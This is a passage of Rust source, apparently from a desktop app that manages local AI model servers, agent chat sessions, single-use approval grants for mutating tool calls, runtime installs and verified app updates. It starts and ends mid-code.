        let mut state = self.inner.lock().unwrap_or_else(|e| e.into_inner());
        state
            .tokens
            .retain(|_, cap| !(cap.engine_id == engine_id && cap.session_id.as_deref() == Some(session_id)));
        state.approvals.retain(|g| g.session_id != session_id);
    }

    /// Revokes all capability tokens and pending approval grants belonging to a deleted project.
    pub fn revoke_project(&self, project_id: &str) {
        let mut state = self.inner.lock().unwrap_or_else(|e| e.into_inner());
        state.tokens.retain(|_, cap| cap.project_id != project_id);
        state
            .approvals
            .retain(|g| g.project_id != project_id && g.target_project_id.as_deref() != Some(project_id));
    }

    /// Records a short-lived, single-use host-side approval grant after an ACP permission request
    /// for an MCP mutating tool is approved (either explicitly by the user or by `Approvals::Never`).
    pub fn record_approval(
        &self,
        project_id: &str,
        session_id: &str,
        tool_name: &str,
        target_project_id: Option<&str>,
        explicit_user: bool,
    ) {
        self.record_approval_for_engine(
            None,
            project_id,
            session_id,
            tool_name,
            target_project_id,
            explicit_user,
        );
    }

    /// Like [`Self::record_approval`], tagging the grant with `engine_id` so stopping or crashing
    /// that ACP engine revokes any unconsumed approval grants immediately.
    pub fn record_approval_for_engine(
        &self,
        engine_id: Option<u64>,
        project_id: &str,
        session_id: &str,
        tool_name: &str,
        target_project_id: Option<&str>,
        explicit_user: bool,
    ) {
        if project_id.is_empty() || session_id.is_empty() {
            return;
        }
        let now = Instant::now();
        let mut state = self.inner.lock().unwrap_or_else(|e| e.into_inner());
        state.approvals.retain(|g| g.expires_at > now);
        state.approvals.push(McpApprovalGrant {
            engine_id,
            project_id: project_id.to_string(),
            session_id: session_id.to_string(),
            tool_name: tool_name.to_string(),
            target_project_id: target_project_id
                .filter(|s| !s.is_empty())
                .map(str::to_string),
            explicit_user,
            expires_at: now + MCP_APPROVAL_TTL,
        });
    }

    /// Atomically consumes one matching unexpired approval grant, returning `true` if authorized.
    pub fn consume_approval(
        &self,
        project_id: &str,
        session_id: &str,
        tool_name: &str,
        target_project_id: Option<&str>,
        require_explicit_user: bool,
    ) -> bool {
        if project_id.is_empty() || session_id.is_empty() {
            return false;
        }
        let now = Instant::now();
        let mut state = self.inner.lock().unwrap_or_else(|e| e.into_inner());
        state.approvals.retain(|g| g.expires_at > now);
        let idx = state.approvals.iter().position(|g| {
            g.project_id == project_id
                && g.tool_name == tool_name
                && (!require_explicit_user || g.explicit_user)
                && g.session_id == session_id
                && match (&g.target_project_id, target_project_id) {
                    (Some(gt), Some(rt)) => gt == rt,
                    (Some(_), None) => false,
                    (None, _) => true,
                }
        });
        if let Some(i) = idx {
            state.approvals.remove(i);
            true
        } else {
            false
        }
    }
}

impl App {
    pub fn new() -> anyhow::Result<Self> {
        Self::new_with_paths(Paths::new()?, true)
    }

    pub(crate) fn new_with_paths(paths: Paths, startup_cleanup: bool) -> anyhow::Result<Self> {
        superviser_core::paths::private_dir(&paths.data)?;
        let paused_downloads =
            crate::paused_downloads::PausedDownloads::load(paths.data.join("paused_downloads.json"));
        if startup_cleanup {
            // Model servers a killed or crashed earlier run left behind.
            runtime::stop_leftovers(&paths.run(), &paths.upstream_api_key().display().to_string());
            secrets::cleanup_stale_ephemeral_keys(&paths);
            // And the chat's Linux VMs; `container` can be slow to answer, so not in the way.
            std::thread::spawn(superviser_core::sandbox::container::stop_chat_leftovers);
            // Sweep abandoned `.part` download files older than a week in the background.
            // Paused downloads keep theirs however old.
            let partial_paths = paths.clone();
            let keep = paused_downloads.partial_dirs(&paths);
            std::thread::spawn(move || {
                let freed = installed::cleanup_stale_partials_keeping(
                    &partial_paths,
                    Duration::from_secs(7 * 24 * 3600),
                    &keep,
                );
                if freed > 0 {
                    tracing::info!("cleaned up {} MB of stale partial downloads", freed / 1_000_000);
                }
            });
        }
        let mut settings: Settings = load_json_or_backup(&paths.settings(), "settings.json");
        DOWNLOAD_CONNECTIONS.store(settings.download_connections, std::sync::atomic::Ordering::Relaxed);
        settings.migrate();
        let conversations = Conversations::new(paths.saved_conversations());
        if startup_cleanup {
            if settings.save_conversations {
                let pruning = Conversations::new(paths.saved_conversations());
                std::thread::spawn(move || pruning.prune());
            } else {
                conversations.clear();
                let splash_cache = paths.splash_prefix_cache();
                if splash_cache.exists() {
                    let _ = std::fs::remove_dir_all(&splash_cache);
                }
                let basalt_cache = paths.basalt_cache_dir();
                if basalt_cache.exists() {
                    let _ = std::fs::remove_dir_all(&basalt_cache);
                }
            }
        }
        let bus = EventBus::new();
        let knowledge = Arc::new(crate::knowledge::KnowledgeManager::new(
            paths.clone(),
            bus.clone(),
        ));
        let feeds = Arc::new(crate::feeds::FeedsManager::new(
            paths.clone(),
            bus.clone(),
        ));
        let pr_watcher = Arc::new(crate::pr_watch::PrWatcher::new(
            &paths.data,
            bus.clone(),
        ));
        let automations = Arc::new(crate::automations::AutomationManager::new(
            &paths.data,
            bus.clone(),
        ));
        let speech = Arc::new(crate::speech::SpeechManager::new(
            paths.clone(),
            bus.clone(),
        ));
        let omni = Arc::new(crate::omni_duplex::OmniDuplexManager::new(
            paths.clone(),
            bus.clone(),
        ));
        let local_http = reqwest::Client::builder()
            .no_proxy()
            .redirect(reqwest::redirect::Policy::none())
            .user_agent("AgentSuperviser/internal")
            .build()
            .context("building internal localhost HTTP client")?;
        let mcp_caps = Arc::new(McpCapabilities::new());
        let chats = crate::agent::Chats::with_approval_hooks(
            mcp_caps.clone(),
            automations.clone(),
            paths.mcp_schema_cache(),
        );
        let initial_thermal_mode = settings.thermal_mode;
        let initial_app_update_state = AppUpdateState::load(&paths);
        let archived_chats_initial = {
            let now_unix = SystemTime::now()
                .duration_since(UNIX_EPOCH)
                .map(|d| d.as_secs())
                .unwrap_or(0);
            let (mut archived_map, mut migrated) =
                load_archived_chats_map(&paths.archived_chats(), now_unix);
            let legacy_settled_path = paths.settled_chats();
            if legacy_settled_path.exists() {
                let (legacy_settled, _) = load_archived_chats_map(&legacy_settled_path, now_unix);
                for (key, ts) in legacy_settled {
                    archived_map.entry(key).or_insert_with(|| {
                        migrated = true;
                        ts
                    });
                }
                let persist_ok = if migrated {
                    match serde_json::to_string(&archived_map)
                        .map_err(anyhow::Error::from)
                        .and_then(|payload| {
                            superviser_core::paths::write_private(
                                &paths.archived_chats(),
                                payload.as_bytes(),
                            )
                            .map_err(anyhow::Error::from)
                        }) {
                        Ok(()) => {
                            migrated = false;
                            true
                        }
                        Err(e) => {
                            tracing::warn!(
                                "failed migrating legacy settled chats into archived_chats: {e}"
                            );
                            false
                        }
                    }
                } else {
                    true
                };
                if persist_ok {
                    let _ = std::fs::remove_file(&legacy_settled_path);
                }
            }
            if migrated
                && let Ok(payload) = serde_json::to_string(&archived_map)
                && let Err(e) = superviser_core::paths::write_private(
                    &paths.archived_chats(),
                    payload.as_bytes(),
                )
            {
                tracing::warn!("failed upgrading archived_chats to timestamped format: {e}");
            }
            archived_map
        };
        let snoozed_chats_initial: BTreeMap<String, u64> =
            load_json_or_backup(&paths.snoozed_chats(), "snoozed_chats.json");
        Ok(Self {
            conversations,
            local_http,
            app_update_state: Mutex::new(initial_app_update_state),
            app_update_status: Mutex::new(AppUpdateStatus::Idle),
            app_update_cancel: Arc::new(AtomicBool::new(false)),
            app_update_lock: tokio::sync::Mutex::new(()),
            memory_watch: crate::memory_watch::MemoryWatch::default(),
            hardware: Hardware::detect(),
            catalog: Catalog::bundled(),
            settings: Mutex::new(settings),
            guard: Mutex::new(None),
            egress: Mutex::new(None),
            container_install_status: Mutex::new(ContainerInstallStatus::Idle),
            bus,
            running: tokio::sync::Mutex::new(HashMap::new()),
            models: Mutex::new(Vec::new()),
            last_activity: Mutex::new(HashMap::new()),
            active_calls: Mutex::new(HashMap::new()),
            on_demand_load_lock: tokio::sync::Mutex::new(()),
            on_demand_loads: Mutex::new(HashMap::new()),
            next_load_id: AtomicU64::new(1),
            loading_pids: Mutex::new(HashMap::new()),
            unloading_models: Arc::new(Mutex::new(HashMap::new())),
            server_lifecycle: tokio::sync::Mutex::new(()),
            judge_lock: tokio::sync::Mutex::new(()),
            judge_server: tokio::sync::Mutex::new(None),
            judge_starting: AtomicBool::new(false),
            judge_resync_needed: AtomicBool::new(false),
            active_judge: Mutex::new(None),
            judge_status: Mutex::new(JudgeStatus::Idle),
            downloads: Mutex::new(HashMap::new()),
            active_downloads: Mutex::new(HashMap::new()),
            resumable_downloads: Mutex::new(HashMap::new()),
            pausing_downloads: Mutex::new(HashSet::new()),
            paused_downloads,
            events: Mutex::new(VecDeque::new()),
            guard_totals: Mutex::new(GuardTotals::default()),
            usage_history: Arc::new(crate::usage_history::UsageHistoryStore::load(
                paths.usage_history(),
            )),
            discovery: Mutex::new(Discovery::default()),
            peers: Arc::new(crate::peers::Peers::new(&paths)),
            peer_tasks: Arc::new(crate::peer_tasks::PeerTasks::new(&paths)),
            installed_cache: Mutex::new(None),
            judge_installed_cache: Mutex::new(None),
            installed_cache_gen: AtomicU64::new(0),
            project_update_lock: Mutex::new(()),
            chats,
            engines: crate::acp::Engines::default(),
            subagents: Arc::new(crate::subagents::SubagentTracker::in_dir(paths.subagents_dir())),
            checkpoints: Arc::new(crate::checkpoints::CheckpointStore::in_dir(paths.checkpoints_dir())),
            turn_stats: Arc::new(crate::turn_stats::TurnStatsStore::in_dir(paths.turn_stats_dir())),
            knowledge,
            feeds,
            speech,
            omni,
            pr_watcher,
            automations,
            threads: Arc::new(crate::threads::ThreadCoordinator::new()),
            mcp_caps,
            chat_models: Mutex::new(load_json_or_backup(&paths.chat_models(), "chat_models.json")),
            archived_chats: Mutex::new(archived_chats_initial),
            snoozed_chats: Mutex::new(snoozed_chats_initial),
            limit_pauses: crate::usage_limit::LimitPauses::load(paths.limit_pauses()),
            pinned_chats: Mutex::new(load_json_or_backup(&paths.pinned_chats(), "pinned_chats.json")),
            chat_worktrees: Mutex::new(load_json_or_backup(&paths.chat_worktrees(), "chat_worktrees.json")),
            chat_parents: Mutex::new(load_json_or_backup(&paths.chat_parents(), "chat-parents.json")),
            chat_titles: Mutex::new(Arc::new(load_json_or_backup(
                &paths.chat_titles(),
                "chat_titles.json",
            ))),
            model_stats: Mutex::new(load_json_or_backup(&paths.model_stats(), "model-stats.json")),
            thermal_pacer: Arc::new(ThermalPacer::new(initial_thermal_mode)),
            paths,
        })
    }

    /// Acquires the shared on-demand model load lock so concurrent background automations / PR
    /// watches never race past `room_for` into simultaneous `load_model` calls.
    pub(crate) async fn lock_on_demand_load(&self) -> tokio::sync::MutexGuard<'_, ()> {
        self.on_demand_load_lock.lock().await
    }

    /// Returns the shared localhost HTTP client (`no_proxy`, no redirects) so internal guard
    /// requests never forward `local_api_key` through system proxies or redirects.
    pub fn local_http_client(&self) -> &reqwest::Client {
        &self.local_http
    }

    pub fn hub() -> Hub {
        Hub::new(secrets::hf_token())
            .with_connections(DOWNLOAD_CONNECTIONS.load(std::sync::atomic::Ordering::Relaxed))
    }

    /// Connections a large model file downloads over (1 = a single stream).
    pub fn download_connections(&self) -> usize {
        DOWNLOAD_CONNECTIONS.load(std::sync::atomic::Ordering::Relaxed)
    }

    /// Takes effect for downloads started (or resumed) afterwards.
    pub fn set_download_connections(&self, n: usize) -> anyhow::Result<()> {
        let n = n.clamp(1, superviser_core::hub_segments::MAX_CONNECTIONS);
        self.settings.lock().unwrap_or_else(|e| e.into_inner()).download_connections = n;
        DOWNLOAD_CONNECTIONS.store(n, std::sync::atomic::Ordering::Relaxed);
        self.save_settings()
    }

    /// Status of the local Apple Silicon MLX runtime (`vllm-mlx`, `mlx-lm`, or bundled sidecar).
    pub fn mlx_runtime_status(&self) -> MlxRuntimeStatus {
        mlx::runtime_status(&self.paths)
    }

    /// Status of the optional on-demand Apple Silicon Splash runtime (`incoai/splash`).
    pub fn splash_runtime_status(&self) -> SplashRuntimeStatus {
        splash::runtime_status(&self.paths)
    }

    /// Status of the Apple Silicon MoEShift SSD-streaming runtime (`davide-troiani/moeshift`).
    pub fn moeshift_runtime_status(&self) -> MoeshiftRuntimeStatus {
        moeshift::runtime_status(&self.paths)
    }

    /// Status of the optional on-demand NVIDIA Blackwell Basalt runtime (`jesdga95/basalt`).
    pub fn basalt_runtime_status(&self) -> BasaltRuntimeStatus {
        basalt::runtime_status(&self.paths)
    }

    /// Status of the Entropy coding harness (embedded baseline vs newer out-of-band sidecar).
    pub fn entropy_runtime_status(&self) -> EntropyRuntimeStatus {
        entropy_runtime::runtime_status(&self.paths)
    }

    /// Removes any app-managed out-of-band Entropy sidecar builds and reverts to the embedded
    /// Entropy harness compiled into the app.
    pub fn remove_entropy_sidecar(&self) -> anyhow::Result<bool> {
        self.engines.stop_backend(crate::acp::AcpBackend::Entropy);
        let removed = entropy_runtime::remove_managed_sidecar(&self.paths)?;
        if removed {
            self.bus.emit(AppEvent::Discovery);
        }
        Ok(removed)
    }

    /// Active `llama-server` binary, build tag, and source (env override, auto-updated, bundled, or PATH).
    pub fn llama_runtime_info(&self) -> Option<LlamaRuntimeInfo> {
        runtime::resolve_llama_server(Some(&self.paths))
    }

    /// Whether any Splash model server is currently loaded or starting.
    pub fn has_running_splash_server(&self) -> bool {
        self.models
            .lock()
            .unwrap()
            .iter()
            .any(|m| m.format.is_splash() && !matches!(m.state, LoadState::Failed { .. }))
    }

    /// Removes the app-managed Splash runtime when no Splash model is currently loaded.
    pub fn remove_splash_runtime(&self) -> anyhow::Result<bool> {
        anyhow::ensure!(
            !self.has_running_splash_server(),
            "Unload any running Splash model before removing the Splash runtime."
        );
        let removed = splash::remove_managed_runtime(&self.paths)?;
        if removed {
            self.bus.emit(AppEvent::Discovery);
        }
        Ok(removed)
    }

    /// Whether any MoEShift model server is currently loaded or starting.
    pub fn has_running_moeshift_server(&self) -> bool {
        self.models
            .lock()
            .unwrap()
            .iter()
            .any(|m| m.format.is_moeshift() && !matches!(m.state, LoadState::Failed { .. }))
    }

    /// Removes the app-managed MoEShift runtime when no MoEShift model is currently loaded.
    pub fn remove_moeshift_runtime(&self) -> anyhow::Result<bool> {
        anyhow::ensure!(
            !self.has_running_moeshift_server(),
            "Unload any running MoEShift model before removing the MoEShift runtime."
        );
        let removed = moeshift::remove_managed_runtime(&self.paths)?;
        if removed {
            self.bus.emit(AppEvent::Discovery);
        }
        Ok(removed)
    }

    /// Whether any Basalt model server is currently loaded or starting.
    pub fn has_running_basalt_server(&self) -> bool {
        self.models
            .lock()
            .unwrap()
            .iter()
            .any(|m| m.format.is_basalt() && !matches!(m.state, LoadState::Failed { .. }))
    }

    /// Removes the app-managed Basalt runtime when no Basalt model is currently loaded.
    pub fn remove_basalt_runtime(&self) -> anyhow::Result<bool> {
        anyhow::ensure!(
            !self.has_running_basalt_server(),
            "Unload any running Basalt model before removing the Basalt runtime."
        );
        let removed = basalt::remove_managed_runtime(&self.paths)?;
        if removed {
            self.bus.emit(AppEvent::Discovery);
        }
        Ok(removed)
    }

    /// Persisted weekly runtime auto-update timestamps and versions.
    pub fn runtime_update_state(&self) -> RuntimeUpdateState {
        RuntimeUpdateState::load(&self.paths)
    }

    /// Enables or disables automatic weekly background updates for `llama.cpp` and MLX.
    pub fn set_auto_update_runtimes(&self, enabled: bool) -> anyhow::Result<()> {
        self.settings.lock().unwrap().auto_update_runtimes = enabled;
        self.save_settings()
    }

    /// Cached persisted Agent Superviser app update check state (no disk I/O).
    pub fn app_update_state(&self) -> AppUpdateState {
        self.app_update_state
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .clone()
    }

    /// Current live in-memory app update status (Idle, Checking, Downloading, Verifying, ReadyToInstall, Error).
    pub fn app_update_status(&self) -> AppUpdateStatus {
        self.app_update_status
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .clone()
    }

    /// Returns the newest available Agent Superviser release strictly newer than the running version.
    pub fn available_app_update(&self) -> Option<AppReleaseInfo> {
        self.app_update_state
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .available_for_current()
            .cloned()
    }

    /// Enables or disables automatic daily background checks for Agent Superviser app updates.
    pub fn set_auto_check_app_updates(&self, enabled: bool) -> anyhow::Result<()> {
        self.settings.lock().unwrap().auto_check_app_updates = enabled;
        self.save_settings()?;
        self.bus.emit(AppEvent::AppUpdate);
        Ok(())
    }

    /// Enables or disables pre-release builds when checking for Agent Superviser app updates.
    pub fn set_app_update_include_prereleases(&self, enabled: bool) -> anyhow::Result<()> {
        self.settings.lock().unwrap().app_update_include_prereleases = enabled;
        self.save_settings()?;
        self.bus.emit(AppEvent::AppUpdate);
        Ok(())
    }

    /// Signals an active app update download to cancel.
    pub fn cancel_app_update(&self) {
        self.app_update_cancel.store(true, Ordering::Release);
    }

    /// Checks GitHub Releases for a newer version of Agent Superviser.
    /// When `force` is `false`, skips the network check if already checked within 24 hours.
    pub async fn check_app_update(&self, force: bool) -> AppUpdateState {
        let _guard = self.app_update_lock.lock().await;
        let now = updates::now_unix_secs();
        let current_state = self.app_update_state();
        if !force && !current_state.is_due(now) {
            return current_state;
        }
        // Keep ReadyToInstall intact if an update is already staged and this is a passive check,
        // or preserve it across manual re-checks when the staged version is still the newest release
        // (or if the manual check fails offline).
        let prior_ready = match self.app_update_status() {
            AppUpdateStatus::ReadyToInstall(staged) => Some(staged),
            _ => None,
        };
        if !force && prior_ready.is_some() {
            return current_state;
        }
        let include_prereleases = self
            .settings
            .lock()
            .unwrap()
            .app_update_include_prereleases;
        *self
            .app_update_status
            .lock()
            .unwrap_or_else(|e| e.into_inner()) = AppUpdateStatus::Checking;
        self.bus.emit(AppEvent::AppUpdate);

        match app_update::check_for_app_update(&self.paths, include_prereleases).await {
            Ok(state) => {
                *self
                    .app_update_state
                    .lock()
                    .unwrap_or_else(|e| e.into_inner()) = state.clone();
                let next_status = match prior_ready {
                    Some(staged)
                        if state
                            .available_for_current()
                            .is_some_and(|r| r.version == staged.version()) =>
                    {
                        AppUpdateStatus::ReadyToInstall(staged)
                    }
                    _ => AppUpdateStatus::Idle,
                };
                *self
                    .app_update_status
                    .lock()
                    .unwrap_or_else(|e| e.into_inner()) = next_status;
                self.bus.emit(AppEvent::AppUpdate);
                state
            }
            Err(e) => {
                let err_msg = format!("{e:#}");
                let updated = {
                    let mut st = self
                        .app_update_state
                        .lock()
                        .unwrap_or_else(|e| e.into_inner());
                    st.last_error = Some(err_msg.clone());
                    st.clone()
                };
                let next_status = if let Some(staged) = prior_ready {
                    AppUpdateStatus::ReadyToInstall(staged)
                } else if force {
                    AppUpdateStatus::Error(err_msg)
                } else {
                    AppUpdateStatus::Idle
                };
                *self
                    .app_update_status
                    .lock()
                    .unwrap_or_else(|e| e.into_inner()) = next_status;
                self.bus.emit(AppEvent::AppUpdate);
                updated
            }
        }
    }

    /// Downloads, SHA-256 verifies, and (on macOS app bundles) signature-verifies & stages the
    /// currently available Agent Superviser update.
    pub async fn download_and_stage_app_update(&self) -> anyhow::Result<StagedAppUpdate> {
        let _guard = self.app_update_lock.lock().await;
        if let AppUpdateStatus::ReadyToInstall(staged) = self.app_update_status() {
            return Ok(staged);
        }
        let release = self
            .available_app_update()
            .context("No newer Agent Superviser update is currently available.")?;
        self.app_update_cancel.store(false, Ordering::Release);
        let version = release.version.clone();
        *self
            .app_update_status
            .lock()
            .unwrap_or_else(|e| e.into_inner()) = AppUpdateStatus::Downloading {
            version: version.clone(),
            done: 0,
            total: release.asset_size.unwrap_or(0),
        };
        self.bus.emit(AppEvent::AppUpdate);

        let mut last_emit = Instant::now();
        let res = app_update::download_and_stage_update(
            &self.paths,
            &release,
            &self.app_update_cancel,
            |done, total| {
                *self
                    .app_update_status
                    .lock()
                    .unwrap_or_else(|e| e.into_inner()) = AppUpdateStatus::Downloading {
                    version: version.clone(),
                    done,
                    total,
                };
                if last_emit.elapsed() >= Duration::from_millis(120) || (total > 0 && done >= total)
                {
                    last_emit = Instant::now();
                    self.bus.emit(AppEvent::AppUpdate);
                }
            },
            || {
                *self
                    .app_update_status
                    .lock()
                    .unwrap_or_else(|e| e.into_inner()) = AppUpdateStatus::Verifying {
                    version: version.clone(),
                };
                self.bus.emit(AppEvent::AppUpdate);
            },
        )
        .await;

        match res {
            Ok(staged) => {
                *self
                    .app_update_status
                    .lock()
                    .unwrap_or_else(|e| e.into_inner()) =
                    AppUpdateStatus::ReadyToInstall(staged.clone());
                self.bus.emit(AppEvent::AppUpdate);
                Ok(staged)
            }
            Err(e) => {
                let cancelled = self.app_update_cancel.load(Ordering::Acquire);
                *self
                    .app_update_status
                    .lock()
                    .unwrap_or_else(|e| e.into_inner()) = if cancelled {
                    AppUpdateStatus::Idle
                } else {
                    AppUpdateStatus::Error(format!("{e:#}"))
                };
                self.bus.emit(AppEvent::AppUpdate);
                Err(e)
            }
        }
    }

    /// Model and judge server processes this app runs (model id, name, pid), loaded or still
    /// loading, for the low-memory alert. The judge has no model id: it isn't unloaded there.
    pub(crate) async fn tracked_server_processes(&self) -> Vec<(Option<String>, String, u32)> {
        let mut out: Vec<(Option<String>, String, u32)> = self
            .running
            .lock()
            .await
            .iter()
            .filter_map(|(id, r)| Some((Some(id.clone()), r.model.name.clone(), r.server.pid()?)))
            .collect();
        let loading: Vec<(u64, u32)> = self
            .loading_pids
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .iter()
            .map(|(load_id, pid)| (*load_id, *pid))
            .collect();
        if !loading.is_empty() {
            let models = self.models.lock().unwrap_or_else(|e| e.into_inner());
            for (load_id, pid) in loading {
                if let Some(m) = models.iter().find(|m| m.load_id == load_id) {
                    out.push((Some(m.id.clone()), m.name.clone(), pid));
                }
            }
        }
        if let Some(pid) = self.judge_server.lock().await.as_ref().and_then(|s| s.pid()) {
            out.push((None, "Safety judge".into(), pid));
        }
        let mut seen = HashSet::new();
        out.retain(|(_, _, pid)| seen.insert(*pid));
        out
    }

    /// Whether any Apple Silicon MLX model server is currently loaded or starting.
    pub fn has_running_mlx_server(&self) -> bool {
        self.models
            .lock()
            .unwrap()
            .iter()
            .any(|m| m.format.is_mlx() && !matches!(m.state, LoadState::Failed { .. }))
    }

    /// Checks for and installs newer `llama.cpp`, Apple Silicon MLX (`mlx-lm`), Splash, and
    /// out-of-band Entropy harness sidecar updates. When `force` is `false`, skips runtimes
    /// already checked within the last 7 days.
    pub async fn check_runtime_updates(&self, force: bool) -> RuntimeUpdateOutcome {
        let outcome = updates::check_and_update_runtimes_with(&self.paths, force, || {
            self.has_running_mlx_server()
        })
        .await;
        if outcome.entropy_updated.is_some() {
            // Only stop idle Entropy sidecar engines so active turns finish cleanly on the
            // retained previous version; the next idle launch picks up the updated binary.
            self.engines.stop_idle_backend(crate::acp::AcpBackend::Entropy);
        }
        if outcome.updated_any() {
            self.bus.emit(AppEvent::Discovery);
        }
        outcome
    }

    /// Installs `mlx-lm` into the app's isolated virtual environment and notifies listeners.
    pub async fn install_mlx_runtime(&self) -> anyhow::Result<MlxRuntimeStatus> {
        mlx::install_managed_runtime(&self.paths).await?;
        let status = self.mlx_runtime_status();
        self.bus.emit(AppEvent::Discovery);
        Ok(status)
    }

    /// Current UI mode (integrated Chat or standalone Server).
    pub fn mode(&self) -> AppMode {
        self.settings.lock().unwrap().mode
    }

    /// Whether the user has explicitly picked Chat or Server mode yet.
    pub fn mode_chosen(&self) -> bool {
        self.settings.lock().unwrap().mode_chosen
    }

    /// Whether the chat sidebar groups threads by project (`true`) or shows a unified list (`false`).
    pub fn sidebar_group_by_project(&self) -> bool {
        self.settings.lock().unwrap().sidebar_group_by_project
    }

    /// Persists the chat sidebar thread grouping preference.
    pub fn set_sidebar_group_by_project(&self, grouped: bool) -> anyhow::Result<()> {
        let changed = {
            let mut settings = self.settings.lock().unwrap();
            let changed = settings.sidebar_group_by_project != grouped;
            settings.sidebar_group_by_project = grouped;
            changed
        };
        if changed {
            self.save_settings()?;
        }
        Ok(())
    }

    /// The main window's last remembered frame.
    pub fn main_window_frame(&self) -> Option<WindowFrame> {
        self.settings.lock().unwrap().main_window_frame
    }

    /// Remembers the main window's frame in memory; returns whether it changed. Call
    /// [`Self::save_main_window_frame`] once resizing settles to write it to disk.
    pub fn remember_main_window_frame(&self, frame: WindowFrame) -> bool {
        let valid = [frame.x, frame.y, frame.width, frame.height]
            .iter()
            .all(|v| v.is_finite())
            && frame.width >= 1.0
            && frame.height >= 1.0;
        if !valid {
            return false;
        }
        let mut settings = self.settings.lock().unwrap();
        let changed = settings.main_window_frame != Some(frame);
        settings.main_window_frame = Some(frame);
        changed
    }

    /// Persists the frame stored by [`Self::remember_main_window_frame`].
    pub fn save_main_window_frame(&self) -> anyhow::Result<()> {
        self.save_settings()
    }

    /// Sets and persists the UI mode (marking mode as chosen) and notifies all open windows
    /// and tray controllers.
    pub fn set_mode(&self, mode: AppMode) -> anyhow::Result<()> {
        let changed = {
            let mut settings = self.settings.lock().unwrap();
            let changed = settings.mode != mode || !settings.mode_chosen;
            settings.mode = mode;
            settings.mode_chosen = true;
            changed
        };
        if changed {
            self.save_settings()?;
            self.bus.emit(AppEvent::Mode(mode));
        }
        Ok(())
    }

    /// External subscription harnesses currently added/enabled for Chat Mode, in canonical order.
    pub fn enabled_subscription_providers(&self) -> Vec<SubscriptionProvider> {
        let enabled = &self.settings.lock().unwrap().enabled_subscription_providers;
        SubscriptionProvider::ALL
            .iter()
            .copied()
            .filter(|p| enabled.contains(p))
            .collect()
    }

    /// Whether `provider` is enabled in Chat Mode.
    pub fn is_subscription_provider_enabled(&self, provider: SubscriptionProvider) -> bool {
        self.settings
            .lock()
            .unwrap()
            .enabled_subscription_providers
            .contains(&provider)
    }

    /// Adds or removes an external subscription harness from Chat Mode, stopping its engine if removed.
    pub fn set_subscription_provider_enabled(
        &self,
        provider: SubscriptionProvider,
        enabled: bool,
    ) -> anyhow::Result<()> {
        let changed = {
            let mut settings = self.settings.lock().unwrap();
            let had = settings.enabled_subscription_providers.contains(&provider);
            if enabled && !had {
                settings.enabled_subscription_providers.push(provider);
            } else if !enabled && had {
                settings
                    .enabled_subscription_providers
                    .retain(|&p| p != provider);
            }
            let changed = had != enabled || !settings.subscription_providers_configured;
            settings.subscription_providers_configured = true;
            changed
        };
        if !enabled {
            self.engines
                .stop_backend(crate::acp::AcpBackend::from_subscription_provider(provider));
        }
        if changed {
            self.save_settings()?;
            self.bus.emit(AppEvent::Providers);
        }
        Ok(())
    }

    /// Seeds default enabled subscription providers once on upgrade if the user has never
    /// explicitly configured them (e.g. preserving Antigravity if `agy` is already installed).
    pub fn seed_default_subscription_providers(&self, providers: &[SubscriptionProvider]) {
        let changed = {
            let mut settings = self.settings.lock().unwrap();
            if settings.subscription_providers_configured
                || !settings.enabled_subscription_providers.is_empty()
                || providers.is_empty()
            {
                false
            } else {
                for &p in providers {
                    if !settings.enabled_subscription_providers.contains(&p) {
                        settings.enabled_subscription_providers.push(p);
                    }
                }
                true
            }
        };
        if changed {
            let _ = self.save_settings();
            self.bus.emit(AppEvent::Providers);
        }
    }

    /// Remembered model ID for an external subscription harness.
    pub fn subscription_model(&self, provider: SubscriptionProvider) -> Option<String> {
        self.settings
            .lock()
            .unwrap()
            .subscription_models
            .get(&provider)
            .cloned()
    }

    /// Persists the preferred model ID for an external subscription harness.
    pub fn set_subscription_model(
        &self,
        provider: SubscriptionProvider,
        model: Option<String>,
    ) -> anyhow::Result<()> {
        {
            let mut settings = self.settings.lock().unwrap();
            match model.filter(|m| !m.trim().is_empty()) {
                Some(m) => {
                    settings.subscription_models.insert(provider, m);
                }
                None => {
                    settings.subscription_models.remove(&provider);
                    settings.subscription_model_selections.remove(&provider);
                }
            }
        }
        self.save_settings()
    }

    /// Normalized family/version selection for an external subscription harness.
    pub fn subscription_model_selection(
        &self,
        provider: SubscriptionProvider,
    ) -> Option<CloudModelSelection> {
        self.settings
            .lock()
            .unwrap()
            .subscription_model_selections
            .get(&provider)
            .cloned()
    }

    /// Persists a normalized family/version selection for an external subscription harness
    /// (also syncing the resolved raw model ID when provided).
    pub fn set_subscription_model_selection(
        &self,
        provider: SubscriptionProvider,
        selection: Option<CloudModelSelection>,
        resolved_raw_id: Option<String>,
    ) -> anyhow::Result<()> {
        {
            let mut settings = self.settings.lock().unwrap();
            match selection {
                Some(sel) => {
                    settings.subscription_model_selections.insert(provider, sel);
                    if let Some(raw) = resolved_raw_id.filter(|s| !s.trim().is_empty()) {
                        settings.subscription_models.insert(provider, raw);
                    }
                }
                None => {
                    settings.subscription_model_selections.remove(&provider);
                    settings.subscription_models.remove(&provider);
                }
            }
        }
        self.save_settings()?;
        self.bus.emit(AppEvent::Providers);
        Ok(())
    }

    fn subscription_reasoning_key(provider: SubscriptionProvider, family_id: &str) -> String {
        format!("{}:{}", provider.id(), family_id.trim().to_ascii_lowercase())
    }

    /// Remembered reasoning level for a cloud model family (`ReasoningLevel::Default` means use model default).
    pub fn subscription_reasoning(
        &self,
        provider: SubscriptionProvider,
        family_id: &str,
    ) -> ReasoningLevel {
        let key = Self::subscription_reasoning_key(provider, family_id);
        self.settings
            .lock()
            .unwrap()
            .subscription_reasoning
            .get(&key)
            .copied()
            .unwrap_or_default()
    }

    /// Persists a reasoning level override for a cloud model family (`Default` clears the override).
    pub fn set_subscription_reasoning(
        &self,
        provider: SubscriptionProvider,
        family_id: &str,
        level: ReasoningLevel,
    ) -> anyhow::Result<()> {
        let key = Self::subscription_reasoning_key(provider, family_id);
        {
            let mut settings = self.settings.lock().unwrap();
            if level == ReasoningLevel::Default {
                settings.subscription_reasoning.remove(&key);
            } else {
                settings.subscription_reasoning.insert(key, level);
            }
        }
        self.save_settings()?;
        self.bus.emit(AppEvent::Reasoning);
        Ok(())
    }

    /// Model IDs hidden from the main Chat model picker for an external subscription harness.
    pub fn hidden_subscription_models(&self, provider: SubscriptionProvider) -> Vec<String> {
        self.settings
            .lock()
            .unwrap()
            .hidden_subscription_models
            .get(&provider)
